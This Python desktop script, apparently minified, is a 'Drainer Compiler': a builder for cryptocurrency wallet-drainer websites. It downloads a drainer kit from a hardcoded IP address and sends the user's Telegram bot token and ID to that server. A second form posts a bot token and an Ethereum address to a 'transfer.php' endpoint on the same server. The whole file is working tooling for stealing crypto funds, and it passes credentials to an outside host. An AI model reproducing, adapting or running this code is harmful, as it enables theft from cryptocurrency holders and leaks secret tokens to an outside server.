b = "bot_token"
U = "both"
T = "Make Transfer"
S = "Compile"
R = "Success"
Q = print
N = str
M = Exception
J = "Error"
I = True
import os as B, shutil as c, subprocess as V, sys as G, zipfile as d


def e():
    try:
        import customtkinter as A, requests
    except ImportError:
        Q("Installing required libraries...")
        V.check_call(
            [G.executable, "-m", "pip", "install", "customtkinter", "requests"]
        )
        B.execv(G.executable, [G.executable] + G.argv)


e()
import customtkinter as A
from tkinter import messagebox as E
import requests as O

A.set_appearance_mode("dark")
A.set_default_color_theme("blue")


def f(url, output_path):
    try:
        A = O.get(url, stream=I)
        A.raise_for_status()
        with open(output_path, "wb") as B:
            for C in A.iter_content(chunk_size=8192):
                B.write(C)
        return I
    except M as D:
        E.showerror(J, f"Failed to download file: {N(D)}")
        return False


def g(domain, bot_token, telegram_id):
    A = "http://45.12.237.214/reg.php"
    B = {"domain": domain, b: bot_token, "telegram_id": telegram_id}
    try:
        C = O.post(A, data=B)
        C.raise_for_status()
        Q(R)
    except M as D:
        Q(f"Error: {N(D)}")


def h():
    O = W.get()
    F = X.get()
    I = Y.get()
    if not all([O, F, I]):
        E.showerror(J, "All fields are required!")
        return
    K.configure(state=A.DISABLED, text="Compiling...")
    H.start()
    C.update()
    T = f"http://45.12.237.214/temp.zip?t={F}&id={I}"
    L = B.path.join(B.getcwd(), "temp.zip")
    if not f(T, L):
        H.stop()
        K.configure(state=A.NORMAL, text=S)
        return
    try:
        D = B.path.join(B.getcwd(), "output")
        if B.path.exists(D):
            c.rmtree(D)
        B.makedirs(D)
        with d.ZipFile(L, "r") as P:
            for Q in P.namelist():
                if not Q.endswith("/"):
                    P.extract(Q, D)
        B.remove(L)
        if B.name == "nt":
            B.startfile(D)
        elif B.name == "posix":
            V.run(["open", D] if G.platform == "darwin" else ["xdg-open", D])
        g(O, F, I)
        E.showinfo(R, f"File compiled successfully!\nOutput folder: {D}")
    except M as U:
        E.showerror(J, f"An error occurred: {N(U)}")
    finally:
        H.stop()
        K.configure(state=A.NORMAL, text=S)


def i():
    B = Z.get()
    D = a.get()
    if not all([B, D]):
        E.showerror(J, "Both fields are required!")
        return
    P.configure(state=A.DISABLED, text="Transferring...")
    C.update()
    F = "http://45.12.237.214/transfer.php"
    G = {b: B, "eth_address": D}
    try:
        H = O.post(F, data=G)
        H.raise_for_status()
        E.showinfo(R, "Transaction has been sent to blockchain")
    except M as I:
        E.showerror(J, f"Failed to send transfer data: {N(I)}")
    finally:
        P.configure(state=A.NORMAL, text=T)


def j():
    D.pack_forget()
    F.pack(pady=20, padx=20, fill=U, expand=I)


def k():
    D.pack_forget()
    L.pack(pady=20, padx=20, fill=U, expand=I)


C = A.CTk()
C.title("Drainer Compiler")
C.geometry("500x400")
D = A.CTkFrame(C)
D.pack(pady=20, padx=20, fill=U, expand=I)
l = A.CTkLabel(D, text="Please choose an action:", font=("Arial", 16))
l.pack(pady=20)
m = A.CTkButton(D, text="Create Drainer", command=j, width=200)
m.pack(pady=10)
n = A.CTkButton(D, text=T, command=k, width=200)
n.pack(pady=10)
F = A.CTkFrame(C)
W = A.CTkEntry(F, placeholder_text="Your website domain (ex: example.com)", width=300)
W.pack(pady=10)
X = A.CTkEntry(F, placeholder_text="Your bot api token from @Botfather", width=300)
X.pack(pady=10)
Y = A.CTkEntry(F, placeholder_text="Your user ID from @Getmyid_bot", width=300)
Y.pack(pady=10)
K = A.CTkButton(F, text=S, command=h)
K.pack(pady=20)
H = A.CTkProgressBar(F, mode="indeterminate", width=300)
H.pack(pady=10)
H.set(0)
L = A.CTkFrame(C)
Z = A.CTkEntry(L, placeholder_text="Bot Token", width=300)
Z.pack(pady=10)
a = A.CTkEntry(L, placeholder_text="Ethereum Address", width=300)
a.pack(pady=10)
P = A.CTkButton(L, text=T, command=i)
P.pack(pady=20)
C.mainloop()
